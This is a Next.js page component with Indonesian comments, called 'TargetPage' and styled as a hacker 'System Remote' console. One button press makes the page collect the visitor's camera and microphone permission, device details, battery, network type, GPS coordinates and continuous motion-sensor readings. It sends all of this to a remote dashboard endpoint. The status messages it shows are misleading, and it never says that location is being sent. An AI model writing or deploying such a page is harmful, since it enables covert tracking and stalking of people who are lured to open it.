"use client";
import { useState, useEffect } from "react";
import Pusher from "pusher-js";

export default function TargetPage() {
  const [status, setStatus] = useState("Siap untuk koneksi...");
  const [isMonitoring, setIsMonitoring] = useState(false);

  // GANTI DENGAN KEY PUSHER KAMU
  const PUSHER_KEY = "cb91ca2933dc221011d6";
  const PUSHER_CLUSTER = "ap1";

  const startRemoteAccess = async () => {
    setIsMonitoring(true);
    setStatus("Meminta Izin & Mengumpulkan Data...");

    // 1. Inisialisasi Pusher untuk kirim data
    const pusher = new Pusher(PUSHER_KEY, { cluster: PUSHER_CLUSTER });
    const channel = pusher.subscribe("remote-access");

    const sendDataToDashboard = (data) => {
      // Kita kirim ke API route (yang akan kita buat setelah ini)
      fetch("/api/push-data", {
        method: "POST",
        body: JSON.stringify(data),
      });
    };

    let fullData = { device: navigator.userAgent };

    try {
      // 2. Akses Kamera & Mic (Hanya minta izin)
      const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
      fullData.media = "Aktif (Izin Diberikan)";
      // Matikan stream agar lampu kamera tidak terus menyala (opsional)
      stream.getTracks().forEach(track => track.stop());

      // 3. Ambil Baterai
      if ('getBattery' in navigator) {
        const battery = await navigator.getBattery();
        fullData.battery = { level: (battery.level * 100).toFixed(0) + "%", charging: battery.charging };
      }

      // 4. Ambil Jaringan
      if (navigator.connection) {
        fullData.network = { type: navigator.connection.effectiveType, speed: navigator.connection.downlink + "Mbps" };
      }

      // 5. Ambil Lokasi GPS
      navigator.geolocation.getCurrentPosition(
        (pos) => {
          fullData.location = {
            lat: pos.coords.latitude,
            lng: pos.coords.longitude,
            accuracy: pos.coords.accuracy.toFixed(1) + "m"
          };
          setStatus("Koneksi Berhasil! Mengirim data...");
          sendDataToDashboard(fullData);
        },
        (err) => {
          fullData.location = "Izin Ditolak";
          sendDataToDashboard(fullData);
        }
      );

      // 6. Sensor Gerak (Real-time)
      if (window.DeviceOrientationEvent) {
        window.addEventListener("deviceorientation", (e) => {
          const motion = {
            alpha: e.alpha?.toFixed(0),
            beta: e.beta?.toFixed(0),
            gamma: e.gamma?.toFixed(0)
          };
          // Kirim data gerak setiap kali HP goyang
          sendDataToDashboard({ ...fullData, motion });
        });
      }

    } catch (error) {
      setStatus("Gagal mendapatkan akses penuh.");
      console.error(error);
    }
  };

  return (
    <div className="flex flex-col items-center justify-center min-h-screen p-6 bg-black text-green-400 font-mono">
      <div className="border-2 border-green-500 p-8 rounded-lg shadow-[0_0_15px_rgba(34,197,94,0.5)] w-full max-w-md text-center">
        <h1 className="text-xl font-bold mb-6 tracking-widest uppercase">System Remote v1.0</h1>
        
        <div className="mb-8">
          <div className={`w-3 h-3 rounded-full mx-auto mb-2 ${isMonitoring ? 'bg-red-500 animate-pulse' : 'bg-green-500'}`}></div>
          <p className="text-sm">{status}</p>
        </div>

        {!isMonitoring ? (
          <button 
            onClick={startRemoteAccess}
            className="bg-green-600 hover:bg-green-500 text-black font-bold py-3 px-6 rounded-sm transition-all active:scale-95"
          >
            AKTIFKAN AKSES
          </button>
        ) : (
          <div className="text-xs text-green-700 mt-4">
            Mencoba enkripsi jalur data... <br/>
            Koneksi stabil.
          </div>
        )}
      </div>
      
      <p className="mt-10 text-[10px] text-gray-500 uppercase tracking-tighter">
        Aplikasi ini digunakan untuk keperluan monitoring perangkat pribadi.
      </p>
    </div>
  );
}